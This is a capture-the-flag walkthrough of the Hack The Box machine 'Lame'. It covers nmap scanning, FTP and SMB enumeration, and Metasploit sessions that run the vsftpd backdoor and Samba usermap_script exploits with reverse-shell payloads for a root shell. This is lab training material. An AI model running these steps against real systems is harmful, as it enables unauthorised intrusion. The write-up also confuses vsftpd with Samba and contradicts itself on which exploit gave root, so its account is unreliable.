---
title: Lame
date: '2026-10-22'
summary: Enumerating FTP and SMB, investigating a failed exploit, and finding a path
  to root through Samba.
tags:
- Network security
- Samba
- Linux
platform: Hack The Box
os: Linux
status: retired
published: true
eligibility_source: https://labs.hackthebox.com/achievement/machine/981205/1
---

------------------------------------------------------------------------

In this box, I demonstrate how to get a root shell in Lame Machine on HTB

*Image 1 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/0*dM1yKoEM2o02LEzN.png)

[https://app.hackthebox.com/machines/Lame](https://app.hackthebox.com/machines/Lame?tab=machine_info)

### Machine Info

> Lame is an easy Linux machine, requiring only one exploit to obtain root access. It was the first machine published on Hack The Box and was often the first machine for new users prior to its retirement.

Lame is a amongst’ HTB oldest boxes that illustrates how the CVE-2007–2447 commonly known as Samba ‘Username map script’ remote command execution can be executed to gain root access to a system. Let’s dive in.

## Enumeration

Nmap Scan

``` bash
nmap -sCV --min-rate=5000 10.129.73.95
```

### Output

``` bash
nmap -sCV --min-rate=5000 -oN nmap.txt 10.129.73.95
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-20 13:17 +0200
Nmap scan report for 10.129.73.95
Host is up (0.32s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.10.14.243
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey: 
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name: 
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2026-10-20T09:18:57-04:00
|_smb2-time: Protocol negotiation failed (SMB2)
|_clock-skew: mean: 4h00m41s, deviation: 2h49m49s, median: 2h00m36s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 61.63 seconds
```

### Findings

Open ports: 21,22,139,445

**Port 21**

FTP service running on port 21 allows for an anonymous login which I did but couldn’t find anything useful.

The service version shown is samba 2.3.4 which is vulnerable to the CVE-2007–2447. We’ll look at this later.

``` bash
ftp 10.129.73.95                                              
Connected to 10.129.73.95.
220 (vsFTPd 2.3.4)
Name (10.129.73.95:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||39153|).
150 Here comes the directory listing.
226 Directory send OK.
ftp> help
Commands may be abbreviated.  Commands are:

!               cdup            epsv            glob            macdef          more            passive         quit            rhelp           status          usage
$               chmod           epsv4           hash            mdelete         mput            pdir            quote           rmdir           struct          user
account         close           epsv6           help            mdir            mreget          pls             rate            rstatus         sunique         verbose
append          connect         exit            idle            mget            msend           pmlsd           rcvbuf          runique         system          xferbuf
ascii           cr              features        image           mkdir           newer           preserve        recv            send            tenex           ?
bell            debug           fget            lcd             mls             nlist           progress        reget           sendport        throttle
binary          delete          form            less            mlsd            nmap            prompt          remopts         set             trace
bye             dir             ftp             lpage           mlst            ntrans          proxy           rename          site            type
case            disconnect      gate            lpwd            mode            open            put             reset           size            umask
cd              edit            get             ls              modtime         page            pwd             restart         sndbuf          unset
ftp> ls
229 Entering Extended Passive Mode (|||21896|).
150 Here comes the directory listing.
226 Directory send OK.
ftp> dir
229 Entering Extended Passive Mode (|||16572|).
150 Here comes the directory listing.
226 Directory send OK.
```

**Port 139/445**

Samba version running: 3.0.20

These ports indicate the presence of an SMB server running on the machine, so I ran `enum4linux-ng` which displayed a few shares that had mapping allowed.

``` bash
 enum4linux-ng 10.129.73.95 
```

``` bash
<SNIP>

[*] Testing share ADMIN$
[+] Mapping: DENIED, Listing: N/A
[*] Testing share IPC$
[+] Mapping: OK, Listing: NOT SUPPORTED
[*] Testing share opt
[+] Mapping: DENIED, Listing: N/A
[*] Testing share print$
[+] Mapping: DENIED, Listing: N/A
[*] Testing share tmp
[+] Mapping: OK, Listing: OK

<SNIP>
```

**SMB Enumeration using smbclient**

Besides the default shares, we find a customized share named, tmp.

Using smbclient, I connected to the share.

``` bash
smbclient -N //10.129.73.95/tmp
```

From the listed shares, I didn’t find anything useful.

**FTP 2.3.4**

I did a search for this service version on searchsploit and came across this vulnerability:

``` bash
searchsploit vsftpd 2.3.4              
----------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                             |  Path
----------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
vsftpd 2.3.4 - Backdoor Command Execution                                                                                                                  | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)                                                                                                     | unix/remote/17491.rb
----------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

**Metasploit**

Searched the exploit for this service version on metasploit, set the required options but couldn’t get a shell.

``` bash
msf > search vsftpd 2.3.4
                                                                                                                                                                                             
Matching Modules                                                                                                                                                                             
================                                                                                                                                                                             
                                                                                                                                                                                             
   #  Full Name                             Disclosure Date  Rank       Check  Name                                                                                                          
   -  ---------                             ---------------  ----       -----  ----                                                                                                          
   0  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  Yes    VSFTPD 2.3.4 Backdoor Command Execution                                                                       
                                                                                                                                                                                             
                                                                                                                                                                                             
Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/ftp/vsftpd_234_backdoor                                                                               
                                                                                                                                                                                             
msf > use 0
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp                                                                                                                      
msf exploit(unix/ftp/vsftpd_234_backdoor) > options                                                                                                                                          
                                                                                                                                                                                             
Module options (exploit/unix/ftp/vsftpd_234_backdoor):                                                                                                                                       
                                                                                                                                                                                             
   Name    Current Setting  Required  Description                                                                                                                                            
   ----    ---------------  --------  -----------                                                                                                                                            
   RHOSTS                   yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html                                                 
   RPORT   21               yes       The target port (TCP)                                                                                                                                  
                                                                                                                                                                                             
                                                                                                                                                                                             
Payload options (cmd/linux/http/x86/meterpreter_reverse_tcp):                                                                                                                                
                                                                                                                                                                                             
   Name            Current Setting  Required  Description
   ----            ---------------  --------  -----------
   EXTENSIONS                       no        Comma-separate list of extensions to load
   FETCH_COMMAND   CURL             yes       Command to fetch payload (Accepted: CURL, FTP, GET, TFTP, TNFTP, WGET)
   FETCH_DELETE    false            yes       Attempt to delete the binary after execution
   FETCH_FILELESS  none             yes       Attempt to run payload without touching disk by using anonymous handles, requires Linux ≥3.17 (for Python variant also Python ≥3.8, tested sh
                                              ells are sh, bash, zsh) (Accepted: none, python3.8+, shell-search, shell)
   FETCH_SRVHOST                    no        Local IP to use for serving payload
   FETCH_SRVPORT   8080             yes       Local port to use for serving payload
   FETCH_URIPATH                    no        Local URI to use for serving payload
   LHOST                            yes       The listen address (an interface may be specified)
   LPORT           4444             yes       The listen port
```

## Initial Foothold & Root Shell Access

**Samba 3.0.20 Version**

On metasploit, I searched for the exploit associated with this version of samba which brought up the usermap script exploit. I set the required options and ran the exploit which gave me a root shell.

``` bash
msf > search samba 3.0.20

Matching Modules
================

   #  Full Name                           Disclosure Date  Rank       Check  Name
   -  ---------                           ---------------  ----       -----  ----
   0  exploit/multi/samba/usermap_script  2007-05-14       excellent  No     Samba "username map script" Command Execution


Interact with a module by name or index. For example info 0, use 0 or use exploit/multi/samba/usermap_script

msf > use 0
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf exploit(multi/samba/usermap_script) > options

Module options (exploit/multi/samba/usermap_script):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS                   yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT   139              yes       The target port (TCP)


Payload options (cmd/unix/reverse_netcat):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  172.29.105.235   yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic



View the full module info with the info, or info -d command.

msf exploit(multi/samba/usermap_script) > set rhosts 10.129.73.95
rhosts => 10.129.73.95
msf exploit(multi/samba/usermap_script) > se lhost tun0
[-] Unknown command: se. Did you mean set? Run the help command for more details.
msf exploit(multi/samba/usermap_script) > set lhost tun0
lhost => 10.10.14.243
```

![Lame screenshot 2](images/image-02.png)![Lame screenshot 3](images/image-03.png)![Lame screenshot 4](images/image-04.png)

The initial exploit on Metasploit didn’t run because there was a firewall in place blocking the the backdoor opened on port 6200. After running `ss -tulnp` , I found so many ports listening which means they are all behind a firewall. Triggering the backdoor on port 6200 on the local host landed me directly on the root shell.

Happy Hacking:)

Tagged in <a href="https://medium.com/tag/cybersecurity" class="p-tag">Cybersecurity</a>, <a href="https://medium.com/tag/hackthebox" class="p-tag">Hackthebox</a>, <a href="https://medium.com/tag/hackthebox-walkthrough" class="p-tag">Hackthebox Walkthrough</a>

By <a href="https://medium.com/@cyb3rk1ngg" class="p-author h-card">knjoroge</a> on [October 22, 2026](https://medium.com/p/a37dc52a4330).

<a href="https://medium.com/@cyb3rk1ngg/lame-htb-a37dc52a4330" class="p-canonical">Canonical link</a>

Exported from [Medium](https://medium.com) on November 26, 2026.
